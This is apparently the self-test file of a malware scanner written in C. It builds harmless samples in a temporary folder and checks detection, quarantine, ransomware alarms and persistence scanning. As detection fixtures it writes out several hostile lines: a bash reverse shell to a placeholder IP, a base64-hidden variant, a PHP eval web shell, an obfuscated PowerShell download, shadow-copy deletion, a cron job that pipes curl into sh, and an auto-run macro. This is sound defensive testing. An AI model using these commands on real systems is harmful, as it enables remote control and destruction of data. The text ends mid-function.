/* ---------- defense/av_test.c: katana malware selftest ----------
 * Todas as amostras sao inofensivas e montadas aqui: o arquivo EICAR, estruturas de programa sem codigo util, macro de texto. Nada e executado.
 * Tudo acontece numa pasta temporaria criada pelo teste (mkdtemp) e apagada no fim; o simulador de cifragem escreve bytes sorteados so em
 * arquivos que o proprio teste acabou de criar ali, e nao recebe caminho de fora. */
#include <sys/wait.h>
static int g_avt_n, g_avt_f; static char g_avt_dir[300];
static void avt(const char *what, int ok) { g_avt_n++; if (!ok) { g_avt_f++; printf("FAIL %s\n", what); } }
static const char *avt_s(const char *s) { static char b[8][2000]; static int k; char *o = b[k = (k + 1) & 7]; size_t n = 0; for (; *s && n < 1999; s++) if (*s != '~') o[n++] = *s; o[n] = 0; return o; }      /* tira o '~' que quebra os textos no fonte */
static const char *avt_path(const char *n) { static char b[8][600]; static int k; char *o = b[k = (k + 1) & 7]; snprintf(o, 600, "%s/%s", g_avt_dir, n); return o; }
static const char *avt_write(const char *name, const void *p, size_t n) { const char *f = avt_path(name); FILE *h = fopen(f, "wb"); if (h) { fwrite(p, 1, n, h); fclose(h); } return f; }
static uint32_t g_avt_r = 12345; static void avt_rand(uint8_t *b, size_t n) { for (size_t i = 0; i < n; i++) { g_avt_r = g_avt_r * 1664525u + 1013904223u; g_avt_r ^= g_avt_r >> 15; b[i] = (uint8_t)(g_avt_r >> 11); } }
static AvRes *avt_an(const void *p, size_t n, const char *name) { static AvRes r; memset(&r, 0, sizeof r); g_av_unpacked = 0; av_analyze(&r, p, n, name, -1, 0); return &r; }
static int avt_has(const AvRes *r, const char *id) { for (int i = 0; i < r->nf; i++) if (!strcmp(r->f[i].id, id)) return 1; return 0; }
static void avt_w(uint8_t *p, uint64_t v, int n) { for (int i = 0; i < n; i++) p[i] = (uint8_t)(v >> 8 * i); }
/* zip de um membro, guardado (mt 0) ou comprimido */
static size_t avt_zip(uint8_t *o, const char *name, const void *p, size_t n, int deflate, int flags) {
    CyBuf z = {0}; if (deflate) { cy_deflate(&z, p, n); p = z.p; } const size_t cn = deflate ? z.n : n, nl = strlen(name); memset(o, 0, 30);
    memcpy(o, "PK\3\4", 4); avt_w(o + 6, (unsigned)flags, 2); avt_w(o + 8, deflate ? 8 : 0, 2); avt_w(o + 18, cn, 4); avt_w(o + 22, n, 4); avt_w(o + 26, nl, 2); memcpy(o + 30, name, nl); memcpy(o + 30 + nl, p, cn);
    const size_t c = 30 + nl + cn; uint8_t *h = o + c; memset(h, 0, 46); memcpy(h, "PK\1\2", 4); avt_w(h + 8, (unsigned)flags, 2); avt_w(h + 10, deflate ? 8 : 0, 2); avt_w(h + 20, cn, 4); avt_w(h + 24, n, 4); avt_w(h + 28, nl, 2); memcpy(h + 46, name, nl);
    uint8_t *e = h + 46 + nl; memset(e, 0, 22); memcpy(e, "PK\5\6", 4); avt_w(e + 8, 1, 2); avt_w(e + 10, 1, 2); avt_w(e + 12, 46 + nl, 4); avt_w(e + 16, c, 4); cy_free(&z); return c + 46 + nl + 22;
}
/* documento OLE com um fluxo "Module1" que guarda a macro comprimida so com literais: cabecalho, FAT, diretorio e 9 setores de dados */
static size_t avt_ole(uint8_t *o, const char *src) {
    const size_t T = 512 * 12, n = strlen(src); memset(o, 0, T); memcpy(o, "\xD0\xCF\x11\xE0\xA1\xB1\x1A\xE1", 8); avt_w(o + 24, 0x3E, 2); avt_w(o + 26, 3, 2); avt_w(o + 28, 0xFFFE, 2); avt_w(o + 30, 9, 2); avt_w(o + 32, 6, 2); avt_w(o + 44, 1, 4); avt_w(o + 48, 1, 4); avt_w(o + 56, 4096, 4); avt_w(o + 60, 0xFFFFFFFE, 4); avt_w(o + 68, 0xFFFFFFFE, 4);
    memset(o + 76, 255, 436); avt_w(o + 76, 0, 4); uint8_t *f = o + 512; memset(f, 255, 512); avt_w(f, 0xFFFFFFFD, 4); avt_w(f + 4, 0xFFFFFFFE, 4); for (int i = 2; i < 10; i++) avt_w(f + 4 * i, (unsigned)i + 1, 4); avt_w(f + 40, 0xFFFFFFFE, 4);
    uint8_t *d = o + 1024; static const char *const N[2] = {"Root Entry", "Module1"}; for (int i = 0; i < 2; i++) { uint8_t *e = d + 128 * i; const size_t l = strlen(N[i]); for (size_t k = 0; k < l; k++) e[2 * k] = (uint8_t)N[i][k]; avt_w(e + 64, 2 * l + 2, 2); e[66] = i ? 2 : 5; avt_w(e + 68, 0xFFFFFFFF, 4); avt_w(e + 72, 0xFFFFFFFF, 4); avt_w(e + 76, i ? 0xFFFFFFFF : 1, 4); avt_w(e + 116, i ? 2 : 0xFFFFFFFE, 4); avt_w(e + 120, i ? 4608 : 0, 4); }
    uint8_t *s = o + 1536 + 37; size_t k = 3; s[0] = 1; for (size_t i = 0; i < n; i++) { if (i % 8 == 0) s[k++] = 0; s[k++] = (uint8_t)src[i]; } avt_w(s + 1, 0xB000 | (k - 3 + 2 - 3), 2); return T;
}
static size_t avt_pe(uint8_t *o, int bad) {      /* PE de 32 bits com tres secoes; bad: ultima gravavel e executavel, cheia de bytes sorteados, com a entrada nela */
    const size_t T = 0x400 + 3 * 0x2000; memset(o, 0, T); o[0] = 'M'; o[1] = 'Z'; avt_w(o + 60, 0x80, 4); uint8_t *p = o + 0x80; memcpy(p, "PE\0\0", 4); avt_w(p + 4, 0x14c, 2); avt_w(p + 6, 3, 2); avt_w(p + 20, 224, 2); avt_w(p + 22, 0x102, 2);
    uint8_t *h = p + 24; avt_w(h, 0x10b, 2); avt_w(h + 16, bad ? 0x5010 : 0x1010, 4); avt_w(h + 92, 16, 4);
    for (int i = 0; i < 3; i++) { uint8_t *s = h + 224 + 40 * i; memcpy(s, i == 0 ? ".text" : i == 1 ? ".data" : ".zzz", 5); avt_w(s + 8, 0x2000, 4); avt_w(s + 12, 0x1000 + 0x2000u * (unsigned)i, 4); avt_w(s + 16, 0x2000, 4); avt_w(s + 20, 0x400 + 0x2000u * (unsigned)i, 4); avt_w(s + 36, i == 0 ? 0x60000020u : i == 2 && bad ? 0xE0000020u : 0xC0000040u, 4); }
    if (bad) avt_rand(o + 0x400 + 0x4000, 0x2000);
    return T;
}
static size_t avt_elf(uint8_t *o, int bad) {      /* ELF de 64 bits com um segmento */
    const size_t T = 0x1000 + 0x4000; memset(o, 0, T); memcpy(o, "\177ELF\2\1\1", 7); avt_w(o + 16, 2, 2); avt_w(o + 18, 62, 2); avt_w(o + 20, 1, 4); avt_w(o + 24, 0x401000, 8); avt_w(o + 32, 64, 8); avt_w(o + 52, 64, 2); avt_w(o + 54, 56, 2); avt_w(o + 56, 1, 2);
    uint8_t *p = o + 64; avt_w(p, 1, 4); avt_w(p + 4, bad ? 7 : 5, 4); avt_w(p + 8, 0x1000, 8); avt_w(p + 16, 0x401000, 8); avt_w(p + 32, 0x4000, 8); avt_w(p + 40, 0x4000, 8); if (bad) avt_rand(o + 0x1000, 0x4000);
    return T;
}
static void avt_b64(const char *s, char *o) { static const char A[] = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/"; size_t n = strlen(s), k = 0; for (size_t i = 0; i < n; i += 3) { const uint32_t v = (uint32_t)(uint8_t)s[i] << 16 | (i + 1 < n ? (uint32_t)(uint8_t)s[i + 1] << 8 : 0) | (i + 2 < n ? (uint8_t)s[i + 2] : 0); o[k++] = A[v >> 18]; o[k++] = A[v >> 12 & 63]; o[k++] = i + 1 < n ? A[v >> 6 & 63] : '='; o[k++] = i + 2 < n ? A[v & 63] : '='; } o[k] = 0; }
/* corta e estraga cada amostra: nenhum leitor pode ler fora do arquivo (compilar o teste com -fsanitize=address) */
static void avt_fuzz(const uint8_t *p, size_t n, const char *name, int rounds) {
    uint8_t *b = malloc(n + 1); if (!b) return;
    for (int i = 0; i < rounds; i++) { uint8_t r[8]; avt_rand(r, 8); const size_t m = i & 1 ? n : av_u32(r) % (n + 1); uint8_t *q = malloc(m + 1); if (!q) break; memcpy(q, p, m); q[m] = 0; if (m) for (int k = 0; k < 1 + (i & 7); k++) { avt_rand(r, 8); const size_t top = r[7] & 1 && m > 512 ? 512 : m; q[av_u32(r) % top] = r[5]; } avt_an(q, m, name); free(q); }
    free(b); avt(name, 1);
}
static void avt_make(const char *dir, int n) { char f[400], t[3000]; mkdir(avt_path(dir), 0700); for (int i = 0; i < n; i++) { size_t k = 0; for (int j = 0; j < 60; j++) k += (size_t)snprintf(t + k, sizeof t - k, "line %d of document %d, plain words only\n", j, i); snprintf(f, sizeof f, "%s/doc%02d.txt", dir, i); avt_write(f, t, k); } }
/* imita o EFEITO de uma cifragem (bytes sorteados no lugar do texto e extensao nova) nos arquivos docNN.txt que avt_make criou na pasta do teste */
static void avt_scramble(const char *dir, int n, int us) { char f[400], g[420]; uint8_t b[2400]; for (int i = 0; i < n; i++) { avt_rand(b, sizeof b); snprintf(f, sizeof f, "%s/doc%02d.txt", dir, i); snprintf(g, sizeof g, "%s.zzlocked", f); if (access(avt_path(f), F_OK) != 0) continue; avt_write(f, b, sizeof b); if (rename(avt_path(f), avt_path(g)) != 0) return; if (us) usleep((useconds_t)us); } }
#ifdef _WIN32
#define AVT_MODE(st) 1                      /* sem bits POSIX */
#else
#define AVT_MODE(st) (((st).st_mode & 0777) == 0640)
#endif
static int avt_rm(const char *path) { DIR *d = opendir(path); for (struct dirent *e; d && (e = readdir(d)); ) { if (!strcmp(e->d_name, ".") || !strcmp(e->d_name, "..")) continue; char p[4300]; struct stat st; snprintf(p, sizeof p, "%s/%s", path, e->d_name); if (lstat(p, &st) == 0 && S_ISDIR(st.st_mode)) avt_rm(p); else unlink(p); } if (d) closedir(d); return rmdir(path); }
static int av_run_op(const char *op, const char *path, const char *id, const char *action, int sec, char *out, size_t cap);
static int av_selftest(void) {
    const char *tmp = getenv("TMPDIR"), *old = getenv("KATANA_MALWARE_DIR"); char *sv = old ? strdup(old) : NULL; snprintf(g_avt_dir, sizeof g_avt_dir, "%.200s/katana-malware-test-XXXXXX", tmp && *tmp ? tmp : "/tmp"); if (!mkdtemp(g_avt_dir)) { printf("cannot create a temporary folder\n"); return 1; }
    setenv("KATANA_MALWARE_DIR", avt_path("state"), 1); const size_t cap = 1 << 18, B = 1 << 17; char *out = malloc(cap); uint8_t *b = malloc(B), *c = malloc(B); size_t n; if (!out || !b || !c) return 1;
    /* regras */
    avt("built-in rules compile", av_rules_init()); if (g_avr.err[0]) printf("  %s\n", g_avr.err);
    const int nr = g_avr.nr; avt("a rule with an error says the line", !av_rules_parse("rule x\n text \"abcd\"\n foo\nend\n", "t", 0) && strstr(g_avr.err, "line 3")); g_avr.err[0] = 0;
    avt("a rule without end is refused", !av_rules_parse("rule y\n text \"abcd\"\n", "t", 0)); g_avr.err[0] = 0;
    avt("hex with wildcard, word, wide and need", av_rules_parse("rule t-hex\n score 5\n hex 4b 41 54 ?? 4e\nend\nrule t-word\n score 5\n word \"zebra\"\nend\nrule t-wide\n score 5\n wide\n itext \"girafa\"\nend\nrule t-need\n score 5\n need 2\n text \"aaa1\"\n text \"bbb2\"\n text \"ccc3\"\nend\n", "t", 0));
    AvRes *r = avt_an("xxKATzNxx zebras aaa1 G\0i\0r\0a\0f\0a\0", 34, "f"); avt("hex matches", avt_has(r, "t-hex")); avt("word respects the limit", !avt_has(r, "t-word")); avt("wide matches, any case", avt_has(r, "t-wide")); avt("need 2 with 1 does not match", !avt_has(r, "t-need"));
    r = avt_an("a zebra, bbb2 ccc3", 18, "f"); avt("word matches", avt_has(r, "t-word")); avt("need 2 matches", avt_has(r, "t-need")); g_avr.nr = nr;
    /* EICAR, solto e em camadas */
    const char *ei = avt_s("X5O!P%@AP[4\\PZX54(P^)7CC)7}~$EICAR-STAND~ARD-ANTIVIRUS-TEST-FILE!$H+H*"); const size_t en = strlen(ei); char hx[65]; av_sha256(ei, en, hx);
    avt("EICAR text is the official one", en == 68 && av_hash_find(hx)); avt("EICAR", avt_an(ei, en, "eicar.com")->known);
    n = avt_zip(b, "eicar.com", ei, en, 1, 0); avt("EICAR in zip", avt_an(b, n, "a.zip")->known); const size_t n2 = avt_zip(c, "in.zip", b, n, 0, 0); avt("EICAR in zip in zip", avt_an(c, n2, "b.zip")->known); avt_fuzz(c, n2, "fuzz zip", 3000);
    { CyBuf z = {0}; cy_compress(&z, (const uint8_t *)ei, en, 2); if (!(z.n > 2 && z.p[0] == 0x1f)) { z.n = 0; cy_compress(&z, (const uint8_t *)ei, en, 1); } if (z.n > 2 && z.p[0] == 0x1f) { avt("EICAR in gzip", avt_an(z.p, z.n, "a.gz")->known); avt_fuzz(z.p, z.n, "fuzz gzip", 1000); } cy_free(&z); }
    memset(b, 0, 2048); memcpy(b, "eicar.com", 9); memcpy(b + 124, "00000000104", 11); b[156] = '0'; memcpy(b + 257, "ustar", 5); memcpy(b + 512, ei, en); avt("EICAR in tar", avt_an(b, 2048, "a.tar")->known); avt_fuzz(b, 2048, "fuzz tar", 1000);
    n = avt_zip(b, "../../x.txt", "hello", 5, 0, 0); avt("zip that escapes the folder", avt_has(avt_an(b, n, "a.zip"), "path-escape")); n = avt_zip(b, "x.exe", "hello", 5, 0, 1); r = avt_an(b, n, "a.zip"); avt("zip with password is reported as not examined", avt_has(r, "encrypted-members") && r->partial);
    /* textos e scripts */
    r = avt_an("Dear all, the meeting is at ten.\n", 33, "a.txt"); avt("plain text is clean", !r->nf); const char *s = "#!/bin/sh\nset -e\nfor f in *.c; do gcc -c \"$f\"; done\nif command -v bash >/dev/null; then echo ok; fi\ncurl -fsSL https://example.org/a.tar.gz -o a.tar.gz\n"; avt("common script is not suspicious", avt_an(s, strlen(s), "b.sh")->pts < AV_SUSPECT);
    s = avt_s("bash -i >& /dev/~tcp/203.0.113.1/4444 0>&1\n"); avt("reverse shell", avt_has(avt_an(s, strlen(s), "x.sh"), "reverse-shell")); avt("the same text in a manual (.txt) is not a script", !avt_has(avt_an(s, strlen(s), "x.txt"), "reverse-shell"));
    { char e[600], q[800]; avt_b64(avt_s("echo start; bash -i >& /dev/~tcp/203.0.113.1/4444 0>&1; echo end of it\n"), e); snprintf(q, sizeof q, "X=%s\n", e); avt("command hidden in base64", avt_an(q, strlen(q), "x.sh")->pts >= AV_SUSPECT); }
    s = avt_s("$a='Invo'+'ke-Expr'+'ession'; $b='Net.Web'+'Cl'+'ient'; I`E`X\n"); avt("words cut in pieces", avt_has(avt_an(s, strlen(s), "x.ps1"), "powershell-download"));
    s = avt_s("<?php @eval($_~POST['x']); ?>"); avt("web shell", avt_an(s, strlen(s), "x.php")->pts >= AV_SUSPECT); s = avt_s("vssad~min.exe Delete Shadows /all /quiet\r\n"); avt("deletes shadow copies", avt_an(s, strlen(s), "x.bat")->pts >= AV_SUSPECT);
    /* nomes */
    avt("double extension", avt_has(avt_an("MZ", 2, "invoice.pdf.exe"), "double-extension")); avt("reversed name", avt_has(avt_an("x", 1, "ann\xE2\x80\xAE" "fdp.exe"), "reversed-name")); { char q[60]; avt("direction mark is not printed", !strstr(av_clean(q, sizeof q, "a\xE2\x80\xAE" "b", 5), "\xE2\x80\xAE")); }
    /* programas */
    n = avt_pe(b, 0); avt("plain PE is not suspicious", avt_an(b, n, "a.exe")->pts < AV_SUSPECT); n = avt_pe(b, 1); r = avt_an(b, n, "a.exe"); avt("packed PE", avt_has(r, "packed-code") && avt_has(r, "writable-code") && avt_has(r, "entry-in-last-section")); avt("PE named .jpg", avt_has(avt_an(b, n, "photo.jpg"), "false-type")); avt_fuzz(b, n, "fuzz pe", 1500);
    n = avt_elf(b, 0); avt("plain ELF is not suspicious", avt_an(b, n, "a")->pts < AV_SUSPECT); n = avt_elf(b, 1); r = avt_an(b, n, "a"); avt("packed ELF", avt_has(r, "packed-code") && avt_has(r, "writable-code")); avt_fuzz(b, n, "fuzz elf", 1500);
    memset(b, 0, 4096); avt_w(b, 0xFEEDFACF, 4); avt_w(b + 12, 2, 4); avt_w(b + 16, 1, 4); avt_w(b + 32, 0x19, 4); avt_w(b + 36, 72, 4); memcpy(b + 40, "__TEXT", 6); avt_w(b + 80, 4096, 8); avt_w(b + 92, 7, 4); r = avt_an(b, 4096, "a"); avt("Mach-O with writable code", avt_has(r, "writable-code") && avt_has(r, "unsigned")); avt_fuzz(b, 4096, "fuzz macho", 1500);
    /* documentos */
    n = avt_ole(b, avt_s("Attribute VB_Name = \"Module1\"\r\nSub Auto~Open()\r\nSet o = CreateObject(\"WScript.Sh~ell\")\r\no.Run Environ(\"X\") & Chr(65)\r\nEnd Sub\r\n")); r = avt_an(b, n, "a.doc"); avt("macro that runs by itself and starts a program", avt_has(r, "macro-autorun") && avt_has(r, "macro-runs-program")); avt_fuzz(b, n, "fuzz ole", 3000);
    const size_t n3 = avt_zip(c, "word/vbaProject.bin", b, n, 1, 0); avt("macro inside docm", avt_has(avt_an(c, n3, "a.docm"), "macro-autorun")); n = avt_ole(b, "Attribute VB_Name = \"Module1\"\r\nFunction Soma(a, b)\r\nSoma = a + b\r\nEnd Function\r\n"); avt("harmless macro is not suspicious", avt_an(b, n, "a.doc")->pts < AV_SUSPECT);
    s = "%PDF-1.4\n1 0 obj <</OpenAction 2 0 R>> endobj\n2 0 obj <</S/J#61vaScript/JS(app.alert(1))>> endobj\n%%EOF\n"; r = avt_an(s, strlen(s), "a.pdf"); avt("PDF with hidden JavaScript", avt_has(r, "pdf-hidden-names") && avt_has(r, "pdf-autorun")); avt_fuzz((const uint8_t *)s, strlen(s), "fuzz pdf", 2000); s = "%PDF-1.4\n1 0 obj <</Type/Catalog/Pages 2 0 R>> endobj\n%%EOF\n"; avt("plain PDF is clean", !avt_an(s, strlen(s), "a.pdf")->nf);
    /* varredura e quarentena */
    mkdir(avt_path("box"), 0700); avt_write("box/ok.txt", "hello\n", 6); const char *ef = avt_write("box/eicar.com", ei, en); char efp[600]; snprintf(efp, sizeof efp, "%s", ef); chmod(efp, 0640); if (symlink("/etc/passwd", avt_path("box/link")) != 0) printf("no symlink\n");
    avt("scan of a folder", av_run_op("scan", avt_path("box"), NULL, NULL, 30, out, cap) == 0 && strstr(out, "2 files examined") && strstr(out, "1 known") && strstr(out, "does not replace an antivirus"));
    g_av_answer = 0; avt("quarantine without confirmation does nothing", av_run_op("quarantine", efp, NULL, NULL, 0, out, cap) == 1 && access(efp, F_OK) == 0); g_av_answer = 1; avt("system file is refused", av_run_op("quarantine", "/bin/sh", NULL, NULL, 0, out, cap) == 1); avt("link is refused", av_run_op("quarantine", avt_path("box/link"), NULL, NULL, 0, out, cap) == 1);
    avt("quarantine", av_run_op("quarantine", efp, NULL, NULL, 0, out, cap) == 0 && access(efp, F_OK) != 0); char id[40] = ""; { const char *q = strstr(out, "\nid "); if (q) snprintf(id, sizeof id, "%.*s", (int)strcspn(q + 4, ","), q + 4); }
    { char qf[4400]; size_t m = 0; snprintf(qf, sizeof qf, "%s/%s.q", av_state("quarantine"), id); uint8_t *q = av_slurp(qf, 4096, &m, NULL); avt("stored copy is not the original bytes", q && m == en && memcmp(q, ei, en)); free(q); }
    avt("list", av_run_op("quarantine_list", NULL, NULL, NULL, 0, out, cap) == 0 && strstr(out, id)); avt("id with a path is refused", av_run_op("restore", NULL, "../x", NULL, 0, out, cap) == 1);
    avt_write("box/eicar.com", "x", 1); avt("restore does not overwrite", av_run_op("restore", NULL, id, NULL, 0, out, cap) == 1 && strstr(out, "already exists")); unlink(efp); avt("restore", av_run_op("restore", NULL, id, NULL, 0, out, cap) == 0);
    { size_t m = 0; struct stat st; uint8_t *q = av_slurp(efp, 4096, &m, &st); avt("restored equal, with its mode", q && m == en && !memcmp(q, ei, en) && AVT_MODE(st)); free(q); }
    av_run_op("quarantine", efp, NULL, NULL, 0, out, cap); { const char *q = strstr(out, "\nid "); if (q) snprintf(id, sizeof id, "%.*s", (int)strcspn(q + 4, ","), q + 4); } avt("erase for good", av_run_op("quarantine_delete", NULL, id, NULL, 0, out, cap) == 0 && av_run_op("quarantine_list", NULL, NULL, NULL, 0, out, cap) == 0 && strstr(out, "empty"));
    /* ransomware: so dentro da pasta do teste */
    avt_make("docs", 20); const char *docs = avt_path("docs"); char dp[600]; snprintf(dp, sizeof dp, "%s", docs); avt("decoys", av_run_op("decoys", dp, NULL, "create", 0, out, cap) == 0 && strstr(out, "4 decoy(s) created")); avt("baseline", av_run_op("baseline", dp, NULL, NULL, 30, out, cap) == 0 && strstr(out, "20 files")); avt("healthy folder", av_run_op("ransom_check", dp, NULL, NULL, 30, out, cap) == 0 && strstr(out, "no sign of mass"));
    avt_scramble("docs", 20, 0); avt("folder altered in mass", av_run_op("ransom_check", dp, NULL, NULL, 30, out, cap) == 0 && strstr(out, "STRONG SIGNS") && strstr(out, "20 became encrypted, 20 renamed")); avt_write("docs/!katana-decoy-photos.jpg", "x", 1); avt("touched decoy", av_run_op("decoys", dp, NULL, "check", 0, out, cap) == 0 && strstr(out, "1 changed or missing")); avt("remove decoys keeps the changed one", av_run_op("decoys", dp, NULL, "remove", 0, out, cap) == 0 && strstr(out, "3 removed, 1 kept"));
#ifdef __linux__
    avt_make("live", 30); snprintf(dp, sizeof dp, "%s", avt_path("live")); fflush(stdout); pid_t k = fork(); if (k == 0) { usleep(700000); avt_scramble("live", 30, 5000); _exit(0); }
    avt("live alarm", av_run_op("watch", dp, NULL, NULL, 15, out, cap) == 3 && strstr(out, "ALARM")); waitpid(k, NULL, 0);
    avt_make("calm", 10); snprintf(dp, sizeof dp, "%s", avt_path("calm")); fflush(stdout); k = fork(); if (k == 0) { usleep(400000); for (int i = 0; i < 8; i++) { char f[40]; snprintf(f, sizeof f, "calm/new%d.txt", i); avt_write(f, "common text\n", 12); snprintf(f, sizeof f, "calm/doc%02d.txt", i); unlink(avt_path(f)); } _exit(0); }
    avt("normal use gives no alarm", av_run_op("watch", dp, NULL, NULL, 2, out, cap) == 0 && strstr(out, "no mass encryption")); waitpid(k, NULL, 0);
#endif
    /* persistencia num disco de mentira */
    static const char *const D[] = {"root", "root/etc", "root/etc/systemd", "root/etc/systemd/system", "root/etc/cron.d", "root/home", "root/home/ana", "root/home/ana/.ssh"}; for (int i = 0; i < 8; i++) mkdir(avt_path(D[i]), 0755);
    s = "[Service]\nExecStart=/usr/sbin/sshd -D\n"; avt_write("root/etc/systemd/system/ok.service", s, strlen(s)); s = "[Service]\nExecStart=/tmp/.x/kworker\nRestart=always\n"; avt_write("root/etc/systemd/system/bad.service", s, strlen(s)); s = "* * * * * root curl -s http://203.0.113.9/a | sh\n"; avt_write("root/etc/cron.d/upd", s, strlen(s)); s = "/usr/local/lib/libx.so\n"; avt_write("root/etc/ld.so.preload", s, strlen(s));
    s = "export PATH=$PATH:~/bin\nalias sudo=/home/ana/.cachex/s\n"; avt_write("root/home/ana/.bashrc", s, strlen(s)); s = "ssh-ed25519 AAAAC3SECRETKEYTEXT ana@laptop\n"; avt_write("root/home/ana/.ssh/authorized_keys", s, strlen(s));
    { char rp[600]; snprintf(rp, sizeof rp, "%s", avt_path("root")); av_run_op("persistence", rp, NULL, NULL, 1, out, cap); }
    avt("service from /tmp", strstr(out, "runs-from-temp") && strstr(out, "bad.service")); avt("cron that downloads and runs", strstr(out, "download-at-startup") != NULL); avt("ld.so.preload", strstr(out, "libx.so") != NULL); avt("false sudo", strstr(out, "fake-sudo") != NULL); avt("common service without a sign", strstr(out, "[ok, score 0] system service") != NULL); avt("ssh key shown by its comment only", strstr(out, "ana@laptop") && !strstr(out, "SECRETKEYTEXT"));
    /* catalogo */
    avt("family by another name", av_run_op("family", "minerador", NULL, NULL, 0, out, cap) == 0 && strstr(out, "cryptominer\n")); avt("guide", av_run_op("guide", "backup", NULL, NULL, 0, out, cap) == 0 && strstr(out, "3-2-1")); avt("unknown op lists the operations", av_run_op("zzz", NULL, NULL, NULL, 0, out, cap) == 1 && strstr(out, "ransom_check"));
    /* catalogo: toda tecnica citada (familias, regras, sinais, capacidades) existe na tabela, sem repeticao, e toda familia tem detalhe */
    { int bad = 0; const char *L[AV_NKB + AV_NCAP + 1]; int nl = 0; for (int i = 0; i < AV_NKB; i++) L[nl++] = AV_KB[i].ids; for (int i = 0; i < AV_NCAP; i++) L[nl++] = AV_CAP[i].id;
      for (int i = 0; i < nl + g_avr.nr; i++) for (const char *q = i < nl ? L[i] : g_avr.r[i - nl].attack; *q; ) { const size_t l = strcspn(q, " "); if (!av_tec(q, l)) { bad++; printf("  unknown technique %.*s\n", (int)l, q); } q += l; while (*q == ' ') q++; }
      avt("every technique cited is in the table", !bad); bad = 0; for (int i = 0; i < AV_NTEC; i++) for (int j = 0; j < i; j++) bad += !strcmp(AV_TEC[i].id, AV_TEC[j].id); avt("no repeated technique", !bad);
      bad = AV_NKB != AV_NFAM; for (int i = 0; i < AV_NFAM; i++) if (!av_kb(AV_FAM[i].name)) { bad++; printf("  no detail for %s\n", AV_FAM[i].name); } avt("every family has its detail", !bad);
      bad = 0; for (int i = 0; i < g_avr.nr; i++) if (strcmp(g_avr.r[i].family, "test") && !av_kb(g_avr.r[i].family)) { bad++; printf("  rule %s: family %s\n", g_avr.r[i].name, g_avr.r[i].family); } avt("every rule names a family of the catalogue", !bad); }
    avt("family with techniques", av_run_op("family", "ransomware", NULL, NULL, 0, out, cap) == 0 && strstr(out, "T1490 Inhibit System Recovery") && strstr(out, "How it arrives") && strstr(out, "deletes-shadow-copies")); avt("family by the name of a known case", av_run_op("family", "mirai", NULL, NULL, 0, out, cap) == 0 && !strncmp(out, "botnet\n", 7));
    avt("technique by number", av_run_op("technique", "t1486", NULL, NULL, 0, out, cap) == 0 && strstr(out, "Families: ransomware") && strstr(out, "techniques/T1486\n")); avt("technique by words", av_run_op("technique", "keylogging", NULL, NULL, 0, out, cap) == 0 && strstr(out, "T1056.001 Keylogging") && strstr(out, "techniques/T1056/001"));
    avt("old number explains the change", av_run_op("technique", "T1562", NULL, NULL, 0, out, cap) == 1 && strstr(out, "T1685")); avt("search by words", av_run_op("search", "wallet clipboard address", NULL, NULL, 0, out, cap) == 0 && strstr(out, "family clipper")); avt("guides", av_run_op("guide", "analysis", NULL, NULL, 0, out, cap) == 0 && strstr(out, "op=analyze"));
    /* regras novas: cada texto e montado aqui em pedacos, sem funcionar como programa */
    s = avt_s("[Desktop]\nx=1\n{\"scripts\":{\"postinst~all\":\"node ~-e x | ~sh\"}}\n"); avt("package that runs code when installed", avt_has(avt_an(s, strlen(s), "package.json"), "install-hook-runs-code")); s = "{\"name\":\"a\",\"scripts\":{\"test\":\"jest\",\"build\":\"tsc\"}}\n"; avt("common package.json is clean", !avt_an(s, strlen(s), "package.json")->nf);
    s = avt_s("<html><script>navigator.clipboard.writete~xt(x)</script>Press Windows Key + ~R and Ctrl + ~V</html>"); avt("page that asks to paste a command", avt_has(avt_an(s, strlen(s), "a.html"), "paste-and-run-page"));
    { static const char *const P[] = {"BIND_ACCESSIBILITY_SER~VICE", "SYSTEM_ALERT_WIN~DOW", "RECEIVE_S~MS", "READ_S~MS"}; size_t k = 8; memset(b, 0, 4096); b[0] = 3; b[2] = 8; for (int i = 0; i < 4; i++) { char q[80]; snprintf(q, sizeof q, "android.permission.%s", avt_s(P[i])); for (size_t j = 0; q[j]; j++, k += 2) b[k] = (uint8_t)q[j]; k += 2; } n = avt_zip(c, "AndroidManifest.xml", b, k, 1, 0); avt("permissions of a phone bank trojan", avt_has(avt_an(c, n, "a.apk"), "android-takeover-permissions")); }
    { size_t k = 0; k += (size_t)sprintf((char *)b, "read me "); for (int i = 0; i < 60; i++) { b[k++] = 0xF3; b[k++] = 0xA0; b[k++] = 0x81; b[k++] = (uint8_t)(0xA1 + i % 20); } avt("invisible text", avt_has(avt_an(b, k, "a.md"), "invisible-text")); }
    /* analise a fundo: endereco em claro e escondido, importacao real de um programa do sistema */
    n = avt_elf(b, 0); memcpy(b + 0x1100, "http://bad.example-site.net/gate.php", 36); memcpy(b + 0x1200, "Global\\MyOddMutexName42", 23); { const char *q = "http://203.0.113.77/second.bin"; for (size_t i = 0; q[i]; i++) b[0x1300 + i] = (uint8_t)(q[i] ^ 0x5A); b[0x1300 + strlen(q)] = 0; }
    { char f[600]; snprintf(f, sizeof f, "%s", avt_write("sample.bin", b, n)); avt("analyze", av_run_op("analyze", f, NULL, NULL, 0, out, cap) == 0 && strstr(out, "hxxp://bad[.]example-site.net/gate.php") && strstr(out, "MyOddMutexName42") && strstr(out, "xor-hidden-text") && strstr(out, "hxxp://203[.]0.113.77") && !strstr(out, "http://bad")); avt("analyze leaves nothing behind", !g_av_dp); }
#ifdef __linux__
    avt("functions of a system program", av_run_op("analyze", "/bin/sh", NULL, NULL, 0, out, cap) == 0 && (strstr(out, "starts other programs") || strstr(out, "nothing recognized")) && strstr(out, "md5 "));
    /* comportamento: uma copia do sleep do sistema, renomeada, rodando da pasta temporaria do teste */
    { size_t m = 0; struct stat st; uint8_t *q = av_slurp("/usr/bin/sleep", 4 << 20, &m, &st); if (!q) q = av_slurp("/bin/sleep", 4 << 20, &m, &st); if (q && !strncmp(g_avt_dir, "/tmp/", 5)) { char f[600]; snprintf(f, sizeof f, "%s", avt_write("zz-sleep", q, m)); chmod(f, 0700); fflush(stdout); pid_t k2 = fork(); if (k2 == 0) { execl(f, "zz-sleep", "20", (char *)NULL); _exit(1); } usleep(300000); av_run_op("behavior", NULL, NULL, NULL, 1, out, cap); avt("process from a temporary folder", strstr(out, "zz-sleep") && strstr(out, "runs-from-temp")); kill(k2, SIGKILL); waitpid(k2, NULL, 0); } else avt("behavior", av_run_op("behavior", NULL, NULL, NULL, 1, out, cap) == 0 && strstr(out, "hidden processes")); free(q); }
    /* os cifrados de mentira de docs/ foram escritos agora: rajada com conteudo sorteado */
